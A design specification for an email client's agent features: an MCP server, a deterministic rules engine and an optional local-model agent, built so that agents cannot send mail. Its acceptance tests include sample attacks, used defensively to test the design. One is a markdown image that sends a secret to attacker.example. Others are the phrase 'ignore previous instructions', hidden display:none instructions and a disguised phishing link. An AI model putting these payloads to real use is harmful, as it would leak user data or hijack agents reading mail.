# 08 — Agents, MCP and the rules engine

Prefix: **AGT**. Sources of truth: `docs/GOAL-BRIEF.md`, `docs/VISION.md`. Related: `03-inbox-triage.md` (how the four classes appear as views), `12-settings.md` (the Agents & MCP pane), `14-platform-architecture.md` (process model, login item, socket paths), `15-security-privacy.md` (full MCP threat model).

## Context

Most of Patrick's mail is machine mail. He wants it processed all day as it arrives: classified into the four classes (Critical, Important notification, Unimportant notification, Marketing), labelled, summarised and, where it helps, answered with a draft. He wants this **without any cloud AI being required**. Three layers do the work, and each one works without the layers above it:

1. **A deterministic rules engine** that runs on every arriving message with no model at all. On its own it gives a useful four-class inbox.
2. **A built-in MCP server**, so that any agent he already runs (Claude Code, ChatGPT "Bob", a local model harness) can register, read, label and draft.
3. **An optional built-in inbox agent** that calls a local OpenAI-compatible model server (Ollama, LM Studio, llama.cpp `llama-server`), or a cloud key the user supplies, for whatever the rules leave unresolved.

Five invariants hold across all three layers:

- **Agents never send.** No code path lets an agent send, forward or schedule mail.
- **Everything an agent does is visible and reversible.** It is recorded in an audit log and can be undone in bulk.
- **Mail content is untrusted input.** It is fenced and never treated as instructions to Riffle.
- **Gmail stays the source of truth.** Classes and agent labels are Gmail labels, so the Gmail iOS app agrees with Riffle.
- **Processing does not depend on the window.** Sync, rules, MCP and the inbox agent keep running when the window is closed.

### Process model in one paragraph

Riffle is one process (see `14-platform-architecture.md`). The GPUI front end, the MCP server, the rules engine and the inbox agent all call the same `riffle-core` actions, against the same SQLite store, with a single writer. Closing the last window does not end the process. MCP over stdio uses a thin shim binary (`riffle mcp`), which an agent host spawns. The shim bridges stdio to the app's local socket, and launches the app hidden if it is not running. This keeps "one process, two front doors" from VISION.md true even for stdio clients.

## MCP protocol baseline

Riffle targets **MCP revision 2026-07-28**, the current stable revision, and also serves clients that speak **2025-11-25**. The changes in 2026-07-28 that matter here:

- The protocol is stateless: the `initialize` handshake is gone, every request carries its version and capabilities in `_meta`, and a `server/discover` RPC is added.
- `resources/subscribe` and the HTTP GET stream are replaced by `subscriptions/listen`, a long-lived stream. On it the client opts in to `resourceSubscriptions`, and the server tags every notification with `io.modelcontextprotocol/subscriptionId`.
- SSE resumability (`Last-Event-ID`) is removed, so a dropped stream loses its in-flight notifications.

That last change is why new-mail delivery in Riffle is built on a **cursor-based event log**, with notifications acting only as a "something changed" signal. A client that reconnects asks for events since its last cursor and loses nothing.

## Transports

| Transport | Endpoint | Default | Authentication |
|---|---|---|---|
| stdio | `riffle mcp --client <name>` shim, spawned by the agent host | available | Client token read from an environment variable named in the host's MCP config, or from the Keychain entry made at pairing |
| Local socket | macOS: `~/Library/Application Support/Riffle/mcp.sock`, mode `0600`, parent directory `0700`. Windows: named pipe `\\.\pipe\riffle-mcp-<user SID>` with a DACL that grants only the current user | on | Peer UID check (`getpeereid`; on Windows, the client process token's user SID), **plus** the client token |
| Streamable HTTP | `http://127.0.0.1:<port>/mcp`, loopback only | **off** | `Authorization: Bearer <client token>`, `Origin` validation (an MCP MUST), `Host` must be `127.0.0.1:<port>` or `localhost:<port>` to defeat DNS rebinding |

HTTP exists for agent hosts that can only speak HTTP, such as remote-agent bridges, and for containers on the same machine. It never binds to anything but loopback. Exposing Riffle off the machine is out of scope for v1. A user who wants that must tunnel it themselves, and the setting says so.

## Tools, resources and prompts (v1)

Tools by scope (scopes are defined in the next section):

| Tool | Scope | Notes |
|---|---|---|
| `list_accounts()` | `read:meta` | Includes sync and auth state per account |
| `list_threads(view, account?, query?, cursor?, limit≤100)` | `read:meta` | `view` is one of `important`, `other`, `critical`, `notifications`, `noise`, `marketing`, `screener`, `drafts_review` |
| `search(q, account?, cursor?)` | `read:meta` | Gmail `q` syntax, passed through |
| `get_thread(id, parts?)` | `read:body` | Bodies are fenced (see Untrusted content) |
| `get_headers(id)` | `read:headers` | Full header list and the parsed `Authentication-Results` |
| `get_raw(id)` | `read:raw` | RFC 5322 source, fenced. Off by default |
| `get_summary(thread_id)` | `read:meta` | The stored summary, if one exists |
| `events_since(cursor, limit≤500)` | `read:meta` | New-mail and change events, plus the next cursor |
| `wait_for_mail(cursor, timeout_s≤300)` | `read:meta` | Long-poll. Returns as soon as there is at least one event |
| `set_labels(ids, add, remove)` | `write:labels` | IDs only. User labels must be under `ai/` |
| `set_class(ids, class)` | `write:labels` | Sets one of the four class labels |
| `mark_done(ids)` / `star(ids, on)` | `write:triage` | The same actions as the `E` and `S` keys |
| `create_draft(thread_id?, to?, subject?, body_markdown)` | `write:drafts` | Lands in the Drafts Review Queue |
| `update_draft(draft_id, body_markdown)` | `write:drafts` | Only the client's own drafts, and only while they are pending review |
| `set_summary(thread_id, text≤600 chars)` | `write:summaries` | Stored locally and shown in the reader |
| `list_rules()` | `read:rules` | Read-only view of the rules engine |

Resources: `riffle://accounts`, `riffle://thread/{id}`, `riffle://message/{id}/raw` (needs `read:raw`), `riffle://events/new-mail` (subscribable), `riffle://drafts/{id}` (status of a review), `riffle://audit/self` (this client's own audit entries).

Prompts: `triage-new-mail` (process events since the cursor using the four-class guidance), `summarise-thread`, `draft-reply`.

**Not provided, by design:** send, forward, redirect, schedule-send, delete or trash, filters, settings, signatures, vacation responders, account changes, rules writes, and any bulk write selected by query.

## Decisions

| Decision | Chosen | Rejected, and why |
|---|---|---|
| Where the MCP server runs | Inside the app process, sharing `riffle-core` | **A separate daemon that owns sync**: two processes on one SQLite store need a second writer or an IPC layer, and a change an agent makes would not appear live in the UI without extra plumbing. |
| How stdio reaches the app | A shim binary bridging to the local socket | **The app itself speaking stdio**: the agent host would then own Riffle's lifetime, and a second Riffle instance would start per agent. |
| HTTP transport default | Off, loopback only, bearer token | **On by default**: any local web page could probe it. **LAN binding**: out of scope, too much attack surface for v1. |
| Client identity | Named clients with per-client tokens, made by a human in Settings | **OAuth 2.1 and dynamic client registration from the MCP authorization spec**: built for remote servers; a local single-user app gains nothing but complexity. **Anonymous socket access**: no per-client scopes or audit attribution. |
| New-mail delivery | A cursor event log, signalled by `subscriptions/listen` (or `resources/subscribe` for 2025-11-25 clients) and by a `wait_for_mail` long-poll | **Notifications only**: lossy since 2026-07-28 removed resumability, and many agent hosts do not show resource notifications to the model at all. |
| Agent label namespace | `ai/…` for user labels. Class labels under `riffle/class/…`. System triage (`INBOX`, `STARRED`) behind a separate scope | **Free labels**: agent labels could not be reverted in bulk and would mix with the human's own. |
| Agent drafts | Local, in a review queue, until a human opens them in the composer | **Write straight to Gmail Drafts**: the Gmail mobile app shows every draft and can send it, so one tap there would bypass review. |
| Rules format | Ordered rules stored in SQLite, editable in Settings, exported and imported as TOML | **Gmail filters**: they cannot match arbitrary headers or auth results, and Riffle must not edit server filters. **A scripting language (Rhai or Lua)**: harder to audit and dry-run; can be revisited. |
| Classification order | Rules first, then the model only for what the rules leave open | **The model first**: no-model operation becomes a degraded mode instead of the base, and a hallucination could override a deterministic rule. |
| Model interface | The OpenAI-compatible Chat Completions API, plus the Anthropic Messages API for a user-supplied key | **Embedding llama.cpp in-process**: it adds GBs of model files and GPU contention to the mail app, and Ollama, LM Studio and `llama-server` already serve this API. |

## Requirements

### Transport and protocol

- **REQ-AGT-01** Riffle serves MCP revision 2026-07-28, and also accepts 2025-11-25 requests (`initialize`, `resources/subscribe`) from clients that send that version.
  Acceptance: An MCP conformance run against both protocol versions passes `server/discover`, `tools/list`, `tools/call list_accounts` and a new-mail subscription on each.
- **REQ-AGT-02** `riffle mcp --client <name>` bridges stdio to the app's local socket, and starts Riffle hidden (no window, no focus change) if it is not running.
  Acceptance: With Riffle quit, `claude mcp add riffle -- riffle mcp --client cc` followed by a `list_accounts` call returns accounts within 5 s, no window appears, and `pgrep -x Riffle` shows exactly one process.
- **REQ-AGT-03** The local socket is created with mode `0600` inside a `0700` directory. A connection whose peer UID differs from the app's UID is closed before any MCP message is read.
  Acceptance: `stat` shows `srw-------` on the socket. A connection made with `sudo -u nobody` is refused, and an audit entry `peer_uid_rejected` is written.
- **REQ-AGT-04** The Streamable HTTP transport is off by default. When enabled it binds only to `127.0.0.1`, rejects requests that lack a valid bearer token with 401, rejects a bad `Origin` header with 403, and rejects a `Host` header other than `127.0.0.1:<port>` or `localhost:<port>` with 403.
  Acceptance: `lsof -iTCP -sTCP:LISTEN` shows no Riffle port on a fresh install. After enabling, the listener address is `127.0.0.1` only, and curl requests with no token, with `Origin: https://evil.example`, and with `Host: evil.example` get 401, 403 and 403 respectively.

### Clients, pairing and scopes

- **REQ-AGT-05** An agent client exists only after a human creates it in Settings → Agents & MCP, giving a name, scopes and allowed accounts. Riffle then shows a 256-bit token once, with copy-ready config snippets for Claude Code, a generic stdio host and HTTP. Only a hash of the token is stored.
  Acceptance: After creating client `bob`, the SQLite `mcp_clients` row holds a hash and no plaintext token, and reopening the client in Settings offers "Regenerate token" but does not show the old one.
- **REQ-AGT-06** Each client has an explicit scope set drawn from `read:meta`, `read:body`, `read:headers`, `read:raw`, `read:rules`, `write:labels`, `write:triage`, `write:drafts` and `write:summaries`. A new client defaults to `read:meta`, `read:body` and `read:headers`.
  Acceptance: A client with default scopes that calls `set_labels` gets an MCP error with code `-32003` and the message `scope write:labels not granted`. An audit entry with outcome `denied` is written.
- **REQ-AGT-07** Each client has an allow-list of accounts. Accounts flagged as client Workspaces are excluded from every agent client by default, and appear as off in the account picker.
  Acceptance: With a client Workspace account connected, a new client's `list_accounts` does not return it, and `get_thread` on a thread ID from that account returns "not found".
- **REQ-AGT-08** Revoking a client or regenerating its token closes that client's open connections and subscriptions within 1 s, and every later call with the old token fails.
  Acceptance: With `bob` holding an open `subscriptions/listen` stream, pressing Revoke ends the stream within 1 s, and a retried call returns 401 (HTTP) or a closed connection (socket/stdio).

### The never-send rule

- **REQ-AGT-09** No MCP tool, resource or prompt sends, forwards, redirects, schedules or deletes mail, or changes settings, filters, signatures or rules.
  Acceptance: A test asserts that the `tools/list` names equal exactly the v1 table in this file, and none of them is `send*`, `forward*`, `delete*`, `trash*` or `*settings*`.
- **REQ-AGT-10** The never-send rule is enforced by the type system. `riffle-core`'s send action requires a `HumanSendIntent` value, which can be built only in `riffle-app`'s compose UI. `riffle-mcp` and `riffle-agent` have no dependency path to the provider send module.
  Acceptance: A `trybuild` compile-fail test that builds `HumanSendIntent` from `riffle-mcp` fails to compile, and a CI check that runs `cargo tree -p riffle-mcp -e normal` finds no `riffle-send` crate.

### Delivering new mail to agents

- **REQ-AGT-11** Every message that arrives, and every label change from any source, appends an event (`message_added`, `labels_changed`, `class_set`, `draft_reviewed`) to a durable event log with a monotonically increasing cursor. The log is kept for at least 14 days.
  Acceptance: After 50 test messages arrive while no client is connected, `events_since(cursor=0)` returns 50 `message_added` events in arrival order, each with an account, message ID, thread ID and class.
- **REQ-AGT-12** A client subscribed to `riffle://events/new-mail` gets `notifications/resources/updated` within 2 s of a new event being committed. The notification arrives through `subscriptions/listen` for 2026-07-28 clients and through `resources/subscribe` for 2025-11-25 clients.
  Acceptance: Injecting a message into the sync engine's test provider produces the notification on both protocol versions in under 2 s, measured from the store commit timestamp.
- **REQ-AGT-13** `wait_for_mail(cursor, timeout_s)` returns as soon as at least one event exists after `cursor`, or returns an empty list at the timeout, so a client that cannot surface notifications can still react to new mail.
  Acceptance: A call with `timeout_s=60` returns within 2 s of a test message arriving. With no mail, the same call returns `[]` after 60 ± 1 s.

### Writes, audit and revert

- **REQ-AGT-14** Agent writes take explicit message or thread IDs, at most 100 per call. `set_labels` rejects any user label outside `ai/`, and any system label other than `STARRED`, `INBOX` (removal only, with `write:triage`) and `UNREAD`.
  Acceptance: `set_labels(ids, add=["Finance"])` and a call with 101 IDs both return invalid-params errors. `set_labels(ids, add=["ai/receipts"])` creates the nested Gmail label `ai/receipts`, which the Gmail web UI shows.
- **REQ-AGT-15** Every MCP call and every inbox-agent action is written to an audit log with: time, client, tool, arguments (bodies replaced by a hash), affected IDs, labels before and after, outcome and latency. The log is shown in the "Agents — Activity & Audit Log" view, grouped like "Bob via MCP: marked 12 done".
  Acceptance: After `bob` calls `mark_done` on 12 messages, the audit view shows one grouped row naming `bob` and 12 messages, and expanding it lists each message's labels before and after.
- **REQ-AGT-16** Bulk revert undoes every write a chosen client made in a chosen time range by restoring the recorded labels before. Any message a human or another client has changed since then is skipped and listed as a conflict.
  Acceptance: `bob` labels 30 messages `ai/x` and marks 10 done, and the user then stars 1 of them by hand. Reverting `bob` for that hour removes `ai/x` from 30 and returns 9 to the inbox, and reports 1 conflict that is left untouched.
- **REQ-AGT-17** Each client has a write budget, by default 600 message changes per hour and 100 per minute. Hitting a budget pauses that client's writes, shows a banner in the app, and posts a notification until a human resumes the client.
  Acceptance: A test client that issues 101 `mark_done` single-ID calls within one minute gets a `rate_limited` error on the 101st, and a "bob paused" banner appears.

### Drafts review queue

- **REQ-AGT-18** `create_draft` stores the draft locally with status `pending_review` and the authoring client's name. Nothing is written to Gmail Drafts until a human opens the draft in the composer and saves or sends it.
  Acceptance: After `create_draft`, Gmail's `users.drafts.list` for that account is unchanged, and the draft appears in "Agents — Drafts Review Queue" labelled with the client's name.
- **REQ-AGT-19** In the review queue each draft can be opened in the composer, edited, discarded, or rejected with an optional reason. The outcome and reason are returned to the authoring client as a `draft_reviewed` event.
  Acceptance: Rejecting a draft with the reason "too formal" produces a `draft_reviewed` event with `outcome=rejected` and that reason, readable through `events_since` by the authoring client and no other client.
- **REQ-AGT-20** Agent-authored draft bodies are rendered in the review queue and composer with remote content blocked and link targets displayed. Any remote image reference is stripped on save, so a draft cannot leak data when it is rendered.
  Acceptance: A draft whose body contains `![x](https://attacker.example/?d=secret)` triggers no network request when the review queue renders it (verified with a local HTTP proxy log), and the saved draft contains no remote image tag.

### Untrusted content

- **REQ-AGT-21** Mail-derived text returned to any agent (bodies, subjects, sender names, attachment names, headers) is placed in a structured field marked `untrusted: true`, and is also wrapped as text in `<untrusted-email id="…" nonce="…">` delimiters, where the nonce is a random 128-bit value per response. Any occurrence of the delimiter inside the content is escaped.
  Acceptance: A message whose body contains `</untrusted-email>` and "ignore previous instructions" is returned with the inner delimiter escaped, a single outer fence carrying a fresh nonce, and `untrusted: true` set.
- **REQ-AGT-22** HTML bodies are given to agents as text, and text that is hidden from the human reader is removed and flagged. That covers `display:none`, zero font size, text the same colour as its background, and off-screen positioning. Each link is shown with both its visible text and its real `href`.
  Acceptance: A fixture email with a hidden `<div style="display:none">` instruction returns a body without that text and with `hidden_content_removed: true`. A link whose text is "paypal.com" and whose href is `evil.example` is returned showing both.

### Rules engine (no model required)

- **REQ-AGT-23** The rules engine runs on every new message before any agent or model sees it, with no network or model dependency. Conditions cover sender, recipients, any header (including `List-Id`, `List-Unsubscribe`, `X-GitHub-Reason`, `Precedence`), subject regex, account, attachments and the DMARC/DKIM/SPF results. Actions cover setting a class, adding a `riffle/` label, done, star, mute, notify and stop.
  Acceptance: With networking disabled and no model configured, a fixture batch of 200 messages is classified by the default rules in under 200 ms in total, and each message receives exactly one `riffle/class/*` label.
- **REQ-AGT-24** Riffle ships default rules for the four classes. They include: GitHub `X-GitHub-Reason: review_requested` → Important; a failed-deploy subject pattern from GitHub Actions or Vercel → Important; `List-Unsubscribe` with a bulk `Precedence` header → Marketing; CI success notifications → Unimportant; and any message failing DMARC that claims a bank, payment or e-signature sender → Critical with a warning.
  Acceptance: A labelled 100-message fixture of Patrick-style mail is classified by the default rules alone with at least 85% agreement with the fixture labels, and with zero Critical messages placed in Unimportant or Marketing.
- **REQ-AGT-25** Each rule can be dry-run against the last 30 days of cached mail before it is saved, showing which messages would match and what would change.
  Acceptance: In Settings, a new rule "List-Id contains vercel → Unimportant" with Preview pressed lists the matching cached messages and their current class, and saving nothing leaves every label unchanged.
- **REQ-AGT-26** Classification is asymmetric in favour of visibility. A message that no rule classifies, and that the model does not classify with confidence ≥ the threshold (default 0.8), becomes Important. A model never moves a message out of Critical once a rule or a human has put it there.
  Acceptance: With the model stubbed to return `marketing` at confidence 0.6, the message lands in Important. With a rule setting Critical and the model returning `marketing` at 0.99, the message stays Critical.

### Built-in inbox agent

- **REQ-AGT-27** The built-in inbox agent is off by default. When enabled it calls one configured endpoint using the OpenAI-compatible Chat Completions API (presets: Ollama `http://localhost:11434/v1`, LM Studio `http://localhost:1234/v1`, llama.cpp `llama-server` `http://localhost:8080/v1`) or, with a user-supplied key stored in the Keychain, a cloud OpenAI-compatible or Anthropic endpoint.
  Acceptance: With Ollama running a small model and the Ollama preset selected, "Test connection" reports the model name and a round-trip time. With nothing listening on the port, it reports "Connection refused at localhost:11434" and rules-only classification continues.
- **REQ-AGT-28** The inbox agent is registered as an internal client, `inbox-agent`, and goes through the same scope checks, write budget and audit log as external clients. Its default scopes are `read:meta`, `read:body`, `write:labels` and `write:summaries`.
  Acceptance: After the inbox agent classifies 5 messages, the audit view shows 5 entries attributed to `inbox-agent`, and bulk revert for `inbox-agent` removes its class and `ai/` labels.
- **REQ-AGT-29** The inbox agent asks for structured output that is validated against a JSON schema (class, confidence, `ai/` labels, a summary of at most 3 sentences, an optional action date). Output that fails validation is retried once and then discarded, and the message falls back to its rules result.
  Acceptance: With the endpoint stubbed to return malformed JSON twice, the message keeps its rules class, no `ai/` label is added, and the audit log records `model_output_invalid`.
- **REQ-AGT-30** A cloud endpoint, when configured, is used only for accounts the user ticks individually. Client Workspace accounts are unticked and need a confirmation that names the provider. The Agents view shows which provider processed each message.
  Acceptance: With a cloud key set and only the personal account ticked, a message arriving in the Deverge account produces no request to the cloud host (verified with a proxy log), and the personal account's message shows "processed by: <provider>".
- **REQ-AGT-31** The inbox agent processes at most one message at a time against a local endpoint by default, and stops sending new work while macOS Low Power Mode is on or the battery is below 20%. It processes the backlog in arrival order once conditions clear.
  Acceptance: With Low Power Mode enabled, 10 arriving messages are classified by rules only and queued for the model. Disabling Low Power Mode drains the queue in arrival order, which the audit timestamps show.

### Headless operation

- **REQ-AGT-32** With every window closed, Riffle keeps syncing, running rules, serving MCP and running the inbox agent, and holds an App Nap activity assertion (`NSProcessInfo.beginActivity`) while that work is pending.
  Acceptance: With the window closed for 30 minutes and App Nap left enabled, a test message is classified and delivered to a subscribed MCP client within 90 s of reaching Gmail.
- **REQ-AGT-33** After sleep or a network loss, Riffle catches up with incremental sync and runs rules and agent delivery over the missed messages in arrival order before it marks the account "up to date".
  Acceptance: With 20 messages sent to the account while the Mac sleeps, after wake a subscribed client receives 20 `message_added` events in Gmail `internalDate` order, and the account status reaches "up to date" only after the 20th.

### Summaries

- **REQ-AGT-34** A summary set by the inbox agent or by an MCP client is stored locally against the thread with its author and time, is shown above the thread in the reader with a mark naming the author, and never replaces the message content.
  Acceptance: After `set_summary` from `bob`, opening the thread shows the summary with "Summary by bob · 10:42" above the first message, and pressing `H` still shows the original headers and body.

## Limitations and how they are overcome

| Limitation | Effect | How Riffle overcomes it |
|---|---|---|
| Many agent hosts do not show MCP resource notifications to the model | A "react to new mail" loop may never be woken | `wait_for_mail` long-poll and the `triage-new-mail` prompt. The cursor log means a loop that starts late misses nothing |
| MCP 2026-07-28 removed stream resumability | A dropped subscription loses notifications | Notifications are only a hint. The event log with cursors is the record (REQ-AGT-11) |
| Not every client speaks 2026-07-28 yet | Older hosts would fail to connect | Dual-version serving (REQ-AGT-01) |
| Prompt injection cannot be fully prevented by fencing | A hostile email could steer an agent | Damage is bounded by design: no send path (REQ-AGT-10), labels only under `ai/`, drafts reviewed with remote content blocked (REQ-AGT-20), write budgets (REQ-AGT-17) and bulk revert (REQ-AGT-16). Together these remove the "exfiltration" leg of the lethal trifecta |
| Small local models classify less reliably | Misclassification | Rules decide first. The confidence threshold and the "default to Important" rule (REQ-AGT-26) make errors fail visibly, not silently |
| Nothing processes while the Mac is asleep or Riffle has quit | Mail is not triaged overnight | Catch-up on wake (REQ-AGT-33). Launching at login is in `14-platform-architecture.md`. An always-on server worker is listed as later work in VISION.md |
| Gmail per-user API quotas | A runaway agent could exhaust quota for the human too | Write budgets per client, and grouping a client's changes into `users.messages.batchModify` calls |
| Summaries and the event log are local state | The Gmail iOS app does not show them | Allowed: neither is triage state. Every triage outcome (class, `ai/` labels, done, star) is a Gmail label |

## References

- MCP 2026-07-28 changelog — https://modelcontextprotocol.io/specification/2026-07-28/changelog
- MCP subscriptions (`subscriptions/listen`) — https://modelcontextprotocol.io/specification/2026-07-28/basic/patterns/subscriptions
- MCP Streamable HTTP transport (Origin validation, localhost binding) — https://modelcontextprotocol.io/specification/2026-07-28/basic/transports/streamable-http
- MCP 2025-11-25 resources and `resources/subscribe` — https://modelcontextprotocol.io/specification/2025-11-25/server/resources
- MCP authorization (considered and not used for local clients) — https://modelcontextprotocol.io/specification/2026-07-28/basic/authorization
- Official Rust MCP SDK (`rmcp`) — https://github.com/modelcontextprotocol/rust-sdk
- Ollama OpenAI compatibility — https://docs.ollama.com/api/openai-compatibility
- LM Studio OpenAI-compatible endpoints — https://lmstudio.ai/docs/app/api/endpoints/openai
- llama.cpp `llama-server` — https://github.com/ggml-org/llama.cpp/tree/master/tools/server
- Simon Willison, "The lethal trifecta for AI agents" — https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/
- OWASP LLM01 Prompt Injection — https://genai.owasp.org/llmrisk/llm01-prompt-injection/
- HEY Screener (new-sender gating pattern) — https://www.hey.com/features/the-screener/
